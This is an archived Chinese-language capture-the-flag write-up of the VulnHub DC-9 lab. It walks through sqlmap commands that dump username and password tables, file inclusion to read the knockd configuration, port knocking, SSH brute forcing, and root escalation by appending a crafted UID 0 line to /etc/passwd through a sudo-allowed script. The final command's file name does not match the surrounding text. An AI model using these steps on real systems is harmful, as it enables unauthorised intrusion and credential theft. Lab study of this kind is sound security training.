---
title: Vulnhub-DC-9
author: Y0n3er
blog_name: Y0n3er's Blog
blog_url: https://y0n3er.github.io/
source_url: https://y0n3er.github.io/2023/07/Vulnhub-DC-9
published_at: '2023-07-10'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: '环境下载地址：DC: 9 ~ VulnHub 开始打靶端口开放访问页面，在search界面经过不断尝试确实存在注入丢进sqlmap看看 1sqlmap -u "http://192.168.75.142/results.php"
  -data "search=1" --dbs 1sqlmap -u "http://192...'
license: 版权归原作者所有
content_hash: sha256:04c0c66c64b85023353e6f5a7782a5f3cdedc9a652a318901c736955dfd3bbc9
---

> **原文标题**：Vulnhub-DC-9
> **作者 / 博客**：Y0n3er（[Y0n3er's Blog](https://y0n3er.github.io/)）
> **原文链接**：<https://y0n3er.github.io/2023/07/Vulnhub-DC-9>
> **发布日期**：2023-07-10 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 环境

下载地址：[DC: 9 ~ VulnHub](https://www.vulnhub.com/entry/dc-9,412/)

## 开始打靶

![image-20230710215518164](./images/01.webp)

端口开放

![image-20230710215632028](./images/02.webp)

访问页面，在search界面经过不断尝试确实存在注入

![image-20230710215648288](./images/03.webp)

丢进sqlmap看看

```
sqlmap -u "http://192.168.75.142/results.php" -data "search=1" --dbs
```

![image-20230710215708752](./images/04.webp)

```
sqlmap -u "http://192.168.75.142/results.php" -data "search=1" -D users --tables
```

![image-20230710215732019](./images/05.webp)

```
sqlmap -u "http://192.168.75.142/results.php" -data "search=1" -D users -T UserDetails --columns
```

![image-20230710215742063](./images/06.webp)

```
sqlmap -u "http://192.168.75.142/results.php" -data "search=1" -D users -T UserDetails -C username,password --dump
```

![image-20230710215806259](./images/07.webp)

都是账号密码，然后去看看另一个库

```
sqlmap -u "http://192.168.75.142/results.php/results.php" -data "search=1" -D Staff -tables
```

![image-20230710215817948](./images/08.webp)

出来两个表，这里选择先看Users表，中间不列出数据了

```
sqlmap -u "http://192.168.75.142/results.php/results.php" -data "search=1" -D Staff -T Users -C Username,Password --dump
```

![image-20230710215827174](./images/09.webp)

![image-20230710215846860](./images/10.webp)

然后去登录，最终在如下位置找到文件包含

![image-20230710215902265](./images/11.webp)

在这里遇到一个新东西，以前没有碰到过
**knockd服务：即敲门端口服务，该服务通过动态的添加iptables规则来隐藏系统开启的服务，使用自定义的一系列序列号来“敲门”，，使系统开启需要访问的服务端口，才能对外访问，不使用时，再使用自定义序列号来“关门”，将端口关闭，不对外监听。进一步提升了服务和系统的安全性，它的默认配置文件是：/etc/knockd.conf**
那么去访问这个文件

![image-20230710215927048](./images/12.webp)

然后使用nc都敲一遍

![image-20230710215950798](./images/13.webp)

然后使用nmap发现22端口打开

![image-20230710220008671](./images/14.webp)

接着把刚刚爆出来的用户密码全部弄一个张表，最终爆出来下面几个用户

![image-20230710220044501](./images/15.webp)

![image-20230710220056987](./images/16.webp)

三个用户经查看啥都没用，但是在用户janitor得到一些列密码

![image-20230710220113563](./images/17.webp)

加入到我们刚刚生成的密码中再爆一次，得到一个新用户

![image-20230710220131358](./images/18.webp)

## 提权

我们执行`sudo -l`看看

![image-20230710220146891](./images/19.webp)

进入这个目录没啥发现，返回上两层发现一个test.py文件

![image-20230710220159542](./images/20.webp)

最终发现它有着写入目录的功能

```python
#!/usr/bin/python

import sys

if len (sys.argv) != 3 :
    print ("Usage: python test.py read append")
    sys.exit (1)

else :
    f = open(sys.argv[1], "r")
    output = (f.read())

    f = open(sys.argv[2], "a")
    f.write(output)
    f.close()
```

通过向/etc/passwd中添加用户达到提权，并且密码需要加密

```
openssl passwd -1 -salt admin1 123456
```

![image-20230710220214807](./images/21.webp)

在Linux上执行，然后跳转到/opt/devstuff/dist/test目录下使用echo命令在/tmp目录下创建一个文件，文件名自定义就行，我使用user，

```
echo 'admin:$1$admin1$kBcb8DdRJKeqQ2e6acZ0J0:0:0::/root:/bin/bash' >> /tmp/user
```

创建完之后使用sudo命令执行user文件将/tmp/test1的内容写入到/etc/passwd文件中，然后使用sudo命令执行test文件将/tmp/user的内容写入到/etc/passwd文件中

```
sudo ./test /tmp/passwd /etc/passwd
```

然后切换账户提权成功

![image-20230710220228195](./images/22.webp)
